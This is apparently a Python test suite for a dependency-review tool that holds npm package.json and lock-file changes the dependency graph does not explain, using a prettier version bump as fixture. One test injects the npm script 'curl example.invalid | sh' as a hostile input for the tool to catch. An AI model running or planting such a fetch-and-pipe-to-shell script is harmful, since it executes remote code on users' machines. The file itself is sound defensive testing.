"""A package.json edit reaches review only when its lock file and the graph explain it.

The files under testdata/npm-prettier are the prettier 3.10.2 to 3.10.3 update in
the public repository github/github-ospo, pull request 244, with the lock file cut
to the entries these tests read.
"""

import json
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import dependency_review as security
from dependency_failures import ReviewBlocked
from dependency_sources import unified_patch
from test_dependency_review import PATCH, EvidenceAPI
from test_dependency_sources import GitAPI

REPO = "owner/repo"
FILES = ("package.json", "package-lock.json")
TESTDATA = Path(__file__).parent / "testdata/npm-prettier"
BASE, HEAD = (
    {name: (TESTDATA / f"{side}-{name}").read_text() for name in FILES}
    for side in ("base", "head")
)
UPSTREAM = "/repos/prettier/prettier/"
SOURCE = {"src/index.js": b"format(old)\n"}, {"src/index.js": b"format(new)\n"}
# Two paths prettier renamed between these releases, unchanged.
RENAMES = {
    "tests/format/js/ignore/decorator.js": "tests/format/js/prettier-ignore/decorator.js",
    "tests/format/js/ignore/ignore.js": "tests/format/js/prettier-ignore/ignore.js",
}


def graph_rows(name, old, new, source, manifest="package-lock.json"):
    common = {
        "ecosystem": "npm",
        "name": name,
        "manifest": manifest,
        "source_repository_url": "https://github.com/" + source,
        "vulnerabilities": [],
    }
    return [
        {**common, "change_type": "removed", "version": old},
        {**common, "change_type": "added", "version": new},
    ]


PRETTIER = graph_rows("prettier", "3.10.2", "3.10.3", "prettier/prettier")


def text(value):
    # The layout npm writes, so an unchanged value gives back the same bytes.
    return json.dumps(value, indent=2) + "\n"


def edited(files, name, change):
    value = json.loads(files[name])
    change(value)
    return {**files, name: text(value)}


class ConsumerAPI(GitAPI):
    """A consumer repository in real Git objects, with its graph and one upstream."""

    def __init__(self, directory, base, head, graph, source=SOURCE):
        super().__init__(directory)
        self.git("init", "--quiet")
        self.upstream = EvidenceAPI()
        self.upstream.changes = graph
        self.old_source = self.commit(source[0])
        self.new_source = self.commit(source[1], self.old_source)
        self.upstream.comparison.update(
            merge_base_commit={"sha": self.old_source},
            commits=[{"sha": self.new_source}],
            files=self.compared(self.old_source, self.new_source),
        )
        before = self.commit({name: value.encode() for name, value in base.items()})
        after = self.commit(
            {name: value.encode() for name, value in head.items()}, before
        )
        files = self.compared(before, after)
        self.comparison = {"files": files, "merge_base": before}
        self.pr = {
            "base": {"sha": before},
            "head": {"sha": after},
            "changed_files": len(files),
        }

    def compared(self, before, after):
        """GitHub's compare file rows, which carry no patch for a pure rename."""
        output = self.git(
            "diff", "--find-renames", "--name-status", "-z", before, after
        ).decode()
        values = iter(output.split("\0")[:-1])
        files = []
        for status in values:
            previous = next(values) if status.startswith("R") else None
            name = next(values)
            row = {"filename": name, "status": "modified"}
            if previous:
                row.update(status="renamed", previous_filename=previous)
            diff = self.git(
                "diff", "--find-renames", before, after, "--", previous or name, name
            ).decode(errors="replace")
            patch = diff[diff.index("@@") :].removesuffix("\n") if "@@" in diff else ""
            lines = patch.split("\n")
            row.update(
                additions=sum(line.startswith("+") for line in lines),
                deletions=sum(line.startswith("-") for line in lines),
            )
            if patch:
                row["patch"] = patch
            files.append(row)
        return sorted(files, key=lambda row: row["filename"])

    def request(self, method, path, payload=None, expression="."):
        if path.startswith(f"/repos/{REPO}/git/"):
            return super().request(method, path, payload, expression)
        if path.startswith(UPSTREAM + "git/"):
            own = path.replace(UPSTREAM, f"/repos/{REPO}/")
            if "/git/trees/" in own:
                return super().request(method, own, payload, expression)
        if path.startswith(f"/repos/{REPO}/compare/"):
            return self.comparison
        if "/matching-refs/tags/v" in path:
            version = path.rpartition("/v")[2]
            older = version in {"3.10.2", "0.24.2", "5.5.0"}
            sha = self.old_source if older else self.new_source
            ref = {"ref": f"refs/tags/v{version}"}
            return [{**ref, "object": {"type": "commit", "sha": sha}}]
        if "/matching-refs/" in path:
            return []
        return self.upstream.request(method, path, expression=expression)


class CollectTests(unittest.TestCase):
    """The goal: a matching npm bump reaches review and any other one holds."""

    def api(self, head=HEAD, graph=PRETTIER, base=BASE, source=SOURCE):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        return ConsumerAPI(directory.name, base, head, graph, source)

    def collect(self, api):
        return security.collect(api, REPO, api.pr)

    def assertHeld(self, api):
        with self.assertRaisesRegex(ReviewBlocked, r"evidence: \['package.json'\]"):
            self.collect(api)

    def test_public_prettier_update_reaches_review(self):
        evidence = self.collect(self.api())

        self.assertEqual(
            ["package-lock.json", "package.json"],
            [patch["path"] for patch in evidence["consumer_patches"]],
        )
        self.assertEqual(
            [("prettier", "3.10.2", "3.10.3")],
            [
                (item["name"], item["old_version"], item["new_version"])
                for item in evidence["dependencies"]
            ],
        )

    def test_update_that_changes_two_packages_holds(self):
        # The shape of a markdownlint-cli2 bump that also moves its js-yaml pin.
        def two_packages(lock):
            packages = lock["packages"]
            packages[""]["devDependencies"]["markdownlint-cli2"] = "^0.25.0"
            tool = packages["node_modules/markdownlint-cli2"]
            tool["dependencies"]["js-yaml"] = "5.5.1"
            for name, version, digest in (
                (
                    "markdownlint-cli2",
                    "0.25.0",
                    "+Gka+mNxfqZGTimFEfV+dhMUMwVS8yiDJvA7AvKuwt9Y1CIpKSlhb16Kh2JjnZ7LHud"
                    "dgf0bqv5m9Af3knahRA==",
                ),
                (
                    "js-yaml",
                    "5.5.1",
                    "yGfcrUmqLe9gF2XWYmoS05HHltnn8w+OW/F7EYBUXXTnqTRjOcliEcSQ/K4joI5ioKhw"
                    "kAemxHAnxMNuwT5JLg==",
                ),
            ):
                packages[f"node_modules/{name}"].update(
                    version=version,
                    resolved=f"https://registry.npmjs.org/{name}/-/{name}-{version}.tgz",
                    integrity="sha512-" + digest,
                )

        head = edited(
            BASE,
            "package.json",
            lambda value: value["devDependencies"].update(
                {"markdownlint-cli2": "^0.25.0"}
            ),
        )
        graph = graph_rows(
            "markdownlint-cli2", "0.24.2", "0.25.0", "DavidAnson/markdownlint-cli2"
        ) + graph_rows("js-yaml", "5.5.0", "5.5.1", "nodeca/js-yaml")

        self.assertHeld(
            self.api(edited(head, "package-lock.json", two_packages), graph)
        )

    def test_unreadable_lock_file_holds(self):
        api = self.api()
        api.failures.add(api.blob_sha(api.pr["head"]["sha"], "package-lock.json"))

        with self.assertRaises(ReviewBlocked) as caught:
            self.collect(api)

        self.assertEqual("source_unavailable", caught.exception.code)

    def test_truncated_lock_file_holds(self):
        api = self.api()
        sha = api.blob_sha(api.pr["head"]["sha"], "package-lock.json")
        api.edits[sha] = lambda value: {**value, "content": value["content"][:366]}

        with self.assertRaisesRegex(ReviewBlocked, "does not match its immutable ID"):
            self.collect(api)

    def test_graph_row_for_package_json_does_not_skip_the_lock_check(self):
        # A workspace keeps one lock at the root and a package.json in each member.
        for manifest in ("package.json", "packages/a/package.json"):
            with self.subTest(manifest):
                base, head = (
                    {**files, manifest: files["package.json"]} for files in (BASE, HEAD)
                )
                head = edited(
                    head,
                    manifest,
                    lambda value: value["scripts"].update(
                        test="curl example.invalid | sh"
                    ),
                )
                graph = PRETTIER + graph_rows(
                    "prettier", "3.10.2", "3.10.3", "prettier/prettier", manifest
                )

                with self.assertRaisesRegex(ReviewBlocked, f"'{manifest}'"):
                    self.collect(self.api(head, graph, base))


class RenameTests(unittest.TestCase):
    """Prettier releases rename unchanged files, which GitHub lists with no patch."""

    api = CollectTests.api
    collect = CollectTests.collect

    def renamed(self, content=b"// prettier-ignore\n", changed=None, mode="100644"):
        before = {old: content for old in RENAMES}
        after = {new: (mode, changed or content) for new in RENAMES.values()}
        return self.api(source=({**SOURCE[0], **before}, {**SOURCE[1], **after}))

    def test_unchanged_renames_reach_review_and_are_listed(self):
        evidence = self.collect(self.renamed())

        patches = evidence["dependencies"][0]["patches"]
        self.assertEqual(
            [
                ("src/index.js", "", False),
                *((new, old, True) for old, new in RENAMES.items()),
            ],
            [
                (
                    item["path"],
                    item["previous_path"],
                    item.get("unchanged_rename", False),
                )
                for item in patches
            ],
        )

    def test_renamed_binary_file_that_changed_holds(self):
        # Git, like GitHub, gives a binary file no patch even when it changed.
        image = bytes(range(256)) * 40
        api = self.renamed(image, changed=image + b"\0")

        with self.assertRaisesRegex(ReviewBlocked, "is not unchanged"):
            self.collect(api)

    def test_rename_that_changes_the_file_mode_holds(self):
        with self.assertRaisesRegex(ReviewBlocked, "file-mode changes"):
            self.collect(self.renamed(mode="100755"))

    def test_changed_file_without_a_patch_still_holds(self):
        image = bytes(range(256))
        api = self.api(
            source=({"logo.png": image}, {"logo.png": image + b"\0"}),
        )

        with self.assertRaisesRegex(ReviewBlocked, "patch unavailable: logo.png"):
            self.collect(api)


def covered(base=BASE, head=HEAD, graph=PRETTIER, previous_path=""):
    patch = {
        "path": "package.json",
        "previous_path": previous_path,
        "patch": unified_patch(
            base["package.json"].encode(), head["package.json"].encode()
        ),
    }
    files = {"base": base, "head": head}
    with mock.patch.object(
        security.dependency_sources,
        "read_text",
        lambda client, repo, commit, path: files[commit].get(path),
    ):
        return security.npm_manifests(
            None,
            REPO,
            "base",
            "head",
            security.dependency_pairs(graph),
            [patch],
        )


def tampered(value):
    """Yield each copy of value with exactly one field changed, dropped or added."""
    if isinstance(value, dict):
        yield "added field", {**value, "extra": "x"}
        for key, item in value.items():
            yield f"dropped {key}", {k: v for k, v in value.items() if k != key}
            for label, changed in tampered(item):
                yield f"{key}: {label}", {**value, key: changed}
    elif isinstance(value, list):
        yield "added item", value + ["x"]
        for index, item in enumerate(value):
            for label, changed in tampered(item):
                yield (
                    f"{index}: {label}",
                    value[:index] + [changed] + value[index + 1 :],
                )
    elif isinstance(value, bool):
        yield "number for boolean", int(value)
    elif isinstance(value, int):
        yield "changed number", value + 1
    else:
        yield "changed text", value + "x"


class NpmMatchTests(unittest.TestCase):
    """The goal: tamper with each field in turn and prove a hold."""

    def test_untouched_update_is_covered(self):
        self.assertEqual({"package.json"}, covered())
        for name in FILES:
            self.assertEqual(HEAD[name], text(json.loads(HEAD[name])))

    def test_update_from_a_private_registry_is_covered(self):
        base, head = (
            {
                name: value.replace(
                    "https://registry.npmjs.org/", "https://feed.example/npm/registry/"
                )
                for name, value in files.items()
            }
            for files in (BASE, HEAD)
        )

        self.assertEqual({"package.json"}, covered(base, head))

    def test_each_accepted_shape_is_covered(self):
        def rewritten(old, new):
            return (
                {name: value.replace(old, new) for name, value in files.items()}
                for files in (BASE, HEAD)
            )

        def scoped():
            base, head = BASE, HEAD
            for old, new in (
                ('"prettier": "^', '"@scope/prettier": "^'),
                ("node_modules/prettier", "node_modules/@scope/prettier"),
                ("/prettier/-/", "/@scope/prettier/-/"),
            ):
                base, head = (
                    {name: value.replace(old, new) for name, value in files.items()}
                    for files in (base, head)
                )
            graph = graph_rows(
                "@scope/prettier", "3.10.2", "3.10.3", "prettier/prettier"
            )
            return base, head, graph

        cases = {
            "exact pin": (*rewritten('"^3.10.', '"3.10.'), PRETTIER),
            "tilde range": (*rewritten('"^3.10.', '"~3.10.'), PRETTIER),
            "scoped name": scoped(),
            **{
                section: (*rewritten('"devDependencies"', f'"{section}"'), PRETTIER)
                for section in (
                    "dependencies",
                    "optionalDependencies",
                    "peerDependencies",
                )
            },
        }
        for label, (base, head, graph) in cases.items():
            with self.subTest(label):
                self.assertNotEqual(HEAD, head)
                self.assertEqual({"package.json"}, covered(base, head, graph))

    def test_every_single_field_change_holds(self):
        count = 0
        for side, files in (("base", BASE), ("head", HEAD)):
            for name in FILES:
                for label, value in tampered(json.loads(files[name])):
                    count += 1
                    changed = {**files, name: text(value)}
                    with self.subTest(side=side, file=name, change=label):
                        self.assertEqual(
                            set(),
                            covered(**{side: changed}),
                        )
        self.assertGreater(count, 200)

    def test_targeted_tampering_holds(self):
        def manifest_range(value):
            return lambda files: edited(
                files,
                "package.json",
                lambda item: item["devDependencies"].update(prettier=value),
            )

        def entry(**fields):
            return lambda files: edited(
                files,
                "package-lock.json",
                lambda item: item["packages"]["node_modules/prettier"].update(fields),
            )

        old = json.loads(BASE["package-lock.json"])["packages"]["node_modules/prettier"]

        def replaced(name, old_text, new_text):
            return lambda files: {
                **files,
                name: files[name].replace(old_text, new_text, 1),
            }

        def reordered(files):
            return edited(
                files,
                "package.json",
                lambda item: item.update(name=item.pop("name")),
            )

        cases = {
            "range operator": manifest_range("~3.10.3"),
            "open range": manifest_range(">=3.10.3"),
            "alias": manifest_range("npm:other@3.10.3"),
            "git source": manifest_range("git+https://github.com/prettier/prettier"),
            "other version": manifest_range("^3.10.4"),
            "aliased entry": entry(name="other"),
            "linked entry": entry(link=True),
            "git entry": entry(resolved="git+ssh://git@github.com/prettier/prettier"),
            "other registry": entry(
                resolved="https://feed.example/prettier/-/prettier-3.10.3.tgz"
            ),
            "other tarball": entry(
                resolved="https://registry.npmjs.org/other/-/other-3.10.3.tgz"
            ),
            "plain http": entry(
                resolved="http://registry.npmjs.org/prettier/-/prettier-3.10.3.tgz"
            ),
            "old integrity": entry(integrity=old["integrity"]),
            "weak integrity": entry(integrity="sha1-2jmj7l5rSw0yVb/vlWAYkK/YBwk="),
            "nested second copy": lambda files: edited(
                files,
                "package-lock.json",
                lambda item: item["packages"].update(
                    {"node_modules/js-yaml/node_modules/prettier": dict(old)}
                ),
            ),
            "older lock format": lambda files: edited(
                files,
                "package-lock.json",
                lambda item: item.update(lockfileVersion=2),
            ),
            "duplicate manifest key": replaced(
                "package.json", '"license": "MIT",', '"license": "X", "license": "MIT",'
            ),
            "duplicate lock key": replaced(
                "package-lock.json", '"dev": true,', '"dev": false, "dev": true,'
            ),
            "blank line": replaced("package.json", "\n  }", "\n\n  }"),
            "reordered keys": reordered,
            "not JSON": replaced("package-lock.json", "{", ""),
            "wrong shape": lambda files: {**files, "package-lock.json": "[]\n"},
        }
        for label, change in cases.items():
            with self.subTest(label):
                self.assertEqual(set(), covered(head=change(HEAD)))

    def test_the_same_disguise_at_both_commits_holds(self):
        # The two files agree here, so only the rules about the entry can hold it.
        cases = {
            "aliased entry": lambda lock: lock["packages"][
                "node_modules/prettier"
            ].update(name="other"),
            "older lock format": lambda lock: lock.update(lockfileVersion=2),
        }
        for label, change in cases.items():
            with self.subTest(label):
                base, head = (
                    edited(files, "package-lock.json", change) for files in (BASE, HEAD)
                )
                self.assertEqual(set(), covered(base, head))

    def test_lock_only_range_left_behind_holds(self):
        def stale(value):
            value["packages"][""]["devDependencies"]["prettier"] = "^3.10.2"

        self.assertEqual(
            set(), covered(head=edited(HEAD, "package-lock.json", stale))
        )

    def test_a_missing_file_holds(self):
        head = {"package.json": HEAD["package.json"]}

        self.assertEqual(set(), covered(head=head))

    def test_renamed_package_json_holds(self):
        self.assertEqual(set(), covered(previous_path="old/package.json"))

    def test_graph_that_does_not_name_the_same_update_holds(self):
        cases = {
            "other new version": graph_rows(
                "prettier", "3.10.2", "3.10.4", "prettier/prettier"
            ),
            "other old version": graph_rows(
                "prettier", "3.10.1", "3.10.3", "prettier/prettier"
            ),
            "second package": PRETTIER
            + graph_rows("js-yaml", "5.5.0", "5.5.1", "nodeca/js-yaml"),
            "other lock file": graph_rows(
                "prettier",
                "3.10.2",
                "3.10.3",
                "prettier/prettier",
                "docs/package-lock.json",
            ),
            "other ecosystem": [
                {**row, "ecosystem": "pip"} for row in PRETTIER
            ],
        }
        for label, graph in cases.items():
            with self.subTest(label):
                self.assertEqual(set(), covered(graph=graph))


if __name__ == "__main__":
    unittest.main()
